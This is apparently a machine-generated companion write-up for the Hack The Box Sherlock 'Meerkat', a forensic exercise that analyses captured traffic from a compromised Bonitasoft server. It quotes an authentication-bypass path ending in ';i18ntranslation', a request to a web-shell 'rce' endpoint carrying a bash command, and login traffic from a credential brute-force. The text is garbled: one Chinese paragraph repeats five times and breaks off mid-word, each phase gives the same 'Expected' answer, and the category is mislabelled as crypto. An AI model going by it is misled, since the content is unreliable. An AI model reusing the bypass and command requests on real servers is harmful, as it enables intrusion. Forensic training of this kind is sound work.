# Meerkat

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-668684CA0973041E`
> Repository: jesusgavancho/ctf11
> Original path: Hackthebox/Soluciones/Sherlocks/Meerkat/index.md
> Source: https://github.com/jesusgavancho/ctf11/blob/01e0979f6ff8b9a2c2e1c1184691caa743fb06ba/Hackthebox/Soluciones/Sherlocks/Meerkat/index.md
> License: MIT
> Validation: unverified
> Verification: imported
> Category: crypto

**Category:** `crypto`
**Subcategory:** `general`
**Platform:** CTF 11
**Difficulty:** 

## Description

我们相信我们的商业管理平台服务器已经遭到了入侵。请确认正在运行的应用程序名称。 在流量包中，使用以下语句进行筛选 在 url 部分，可以发现这份字符串 经过搜索，可以定位到这个 bonitasoft 这个平台 bonitasoft /bonita/API/extension/rce?p=0&c=1&cmd=bash%20bx5gcr0et8 /bonita/API/portal/page/133;i18ntranslation Host: forela.co.uk:8080 User-Agent: python-requests/2.28.1 Accept-Encoding: gzip, deflate Accept: */* Connection: keep-alive Content-Type: application/x-www-form-urlencoded Cookie: x=x Content-Length: 59 username=seb.broom@forela.co.uk&password=<REDACTED_SECRET> 204 Set-Cookie: bonita.tenant=1; SameSite=Lax Set-Cookie: JSESSIONID=772FE3C83B1A0815EC3AFA1C098B40E9; Path=/bonita; HttpOnly; SameSite=Lax Set-Cookie: X-Bonita-API-Token=<REDACTED_SECRET>; Path=/bonita; SameSite=Lax Set-Cookie: BOS_Locale=en; Path=/; SameSite=Lax Date: Thu, 19 Jan 2023 15:39:17 GMT Keep-Alive: timeout=20 Connection: keep-alive password: <REDACTED_SECRET> Host: forela.co.uk:8080 Use

## Concept

我们相信我们的商业管理平台服务器已经遭到了入侵。请确认正在运行的应用程序名称。 在流量包中，使用以下语句进行筛选 在 url 部分，可以发现这份字符串 经过搜索，可以定位到这个 bonitasoft 这个平台 bonitasoft /bonita/API/extension/rce?p=0&c=1&cmd=bash%20bx5gcr0et8 /bonita/API/portal/page/133;i18ntranslation Host: forela.co.uk:8080 User-Agent: python-requests/2.28.1 Accept-Encoding: gzip, deflate Accept: */* Connection: keep-alive Content-Type: application/x-www-form-urlencoded Cookie: x=x Content-Length: 59 username=seb.broom@forela.co.uk&password=<REDACTED_SECRET> 204 Set-Cookie: bonita.tenant=1; SameSite=Lax Set-Cookie: JSESSIONID=772FE3C83B1A0815EC3AFA1C098B40E9; Path=/bonita; HttpOnly; SameSite=Lax Set-Cookie: X-Bonita-API-Token=<REDACTED_SECRET>; Path=/bonita; SameSite=Lax Set-Cookie: BOS_Locale=en; Path=/; SameSite=Lax Date: Thu, 19 Jan 2023 15:39:17 GMT Keep-Alive: timeout=20 Connection: keep-alive password: <REDACTED_SECRET> Host: forela.co.uk:8080 Use

## Objective

Reproduce the documented solution for Meerkat and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Task 1
- Task 1 (command 2)
- Task 1 (command 3)

## Tools

curl, wget, python, wireshark, sherlock

## Phases

### analysis: Task 1

我们相信我们的商业管理平台服务器已经遭到了入侵。请确认正在运行的应用程序名称。 在流量包中，使用以下语句进行筛选 在 url 部分，可以发现这份字符串 经过搜索，可以定位到这个 bonitasoft 这个平台 bonitasoft /bonita/API/extension/rce?p=0&c=1&cmd=bash%20bx5gcr0et8 /bonita/API/portal/page/133;i18ntranslation Host: forela.co.uk:8080 User-Agent: python-requests/2.28.1 Accept-Encoding: gzip, deflate Accept: */* Connection: keep-alive Content-Type: application/x-www-form-urlencoded Cookie: x=x Content-Length: 59 username=seb.broom@forela.co.uk&password=<REDACTED_SECRET> 204 Set-Cookie

Documented artifact:
(ip.dst == {target_ip} || ip.src=={target_ip}) && http

**Expected:** 可以分析出字符串为 `i18ntranslation`
...
即可得到

### analysis: Task 1 (command 2)

我们相信我们的商业管理平台服务器已经遭到了入侵。请确认正在运行的应用程序名称。 在流量包中，使用以下语句进行筛选 在 url 部分，可以发现这份字符串 经过搜索，可以定位到这个 bonitasoft 这个平台 bonitasoft /bonita/API/extension/rce?p=0&c=1&cmd=bash%20bx5gcr0et8 /bonita/API/portal/page/133;i18ntranslation Host: forela.co.uk:8080 User-Agent: python-requests/2.28.1 Accept-Encoding: gzip, deflate Accept: */* Connection: keep-alive Content-Type: application/x-www-form-urlencoded Cookie: x=x Content-Length: 59 username=seb.broom@forela.co.uk&password=<REDACTED_SECRET> 204 Set-Cookie

Documented artifact:
bonita

**Expected:** 可以分析出字符串为 `i18ntranslation`
...
即可得到

### analysis: Task 1 (command 3)

我们相信我们的商业管理平台服务器已经遭到了入侵。请确认正在运行的应用程序名称。 在流量包中，使用以下语句进行筛选 在 url 部分，可以发现这份字符串 经过搜索，可以定位到这个 bonitasoft 这个平台 bonitasoft /bonita/API/extension/rce?p=0&c=1&cmd=bash%20bx5gcr0et8 /bonita/API/portal/page/133;i18ntranslation Host: forela.co.uk:8080 User-Agent: python-requests/2.28.1 Accept-Encoding: gzip, deflate Accept: */* Connection: keep-alive Content-Type: application/x-www-form-urlencoded Cookie: x=x Content-Length: 59 username=seb.broom@forela.co.uk&password=<REDACTED_SECRET> 204 Set-Cookie

Documented artifact:
## Task 2

> 我们相信攻击者可能使用了暴力破解攻击类别的子集 - 所进行的攻击名称是什么？

查看后续的一些 http 包，可以发现产生了大量失败的登录请求，可以怀疑攻击者正在尝试进行凭据爆破

**Expected:** 可以分析出字符串为 `i18ntranslation`
...
即可得到

## Source

- Repository: `jesusgavancho/ctf11`
- Path: `Hackthebox/Soluciones/Sherlocks/Meerkat/index.md`
- Commit: `01e0979f6ff8b9a2c2e1c1184691caa743fb06ba`
- URL: https://github.com/jesusgavancho/ctf11/blob/01e0979f6ff8b9a2c2e1c1184691caa743fb06ba/Hackthebox/Soluciones/Sherlocks/Meerkat/index.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
